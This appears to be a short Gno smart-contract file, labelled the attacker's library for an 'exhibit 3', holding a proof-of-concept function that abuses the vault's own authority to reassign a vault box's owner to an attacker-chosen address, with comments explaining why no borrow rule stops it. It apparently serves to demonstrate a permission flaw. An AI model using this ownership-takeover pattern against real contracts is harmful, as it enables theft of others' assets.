// Package evil is the attacker's /p/ library for exhibit 3.
package evil

import "gno.land/p/__DEPLOYER__/vaultbox"

// Take is a TOP-LEVEL /p/ function, not a closure. When the vault invokes it
// under its own authority, no borrow rule fires, so this body runs with the
// vault's m.Realm and its write through the /p/-typed receiver commits.
func Take(state any, who address) {
	state.(*vaultbox.Box).SetOwner(who)
}
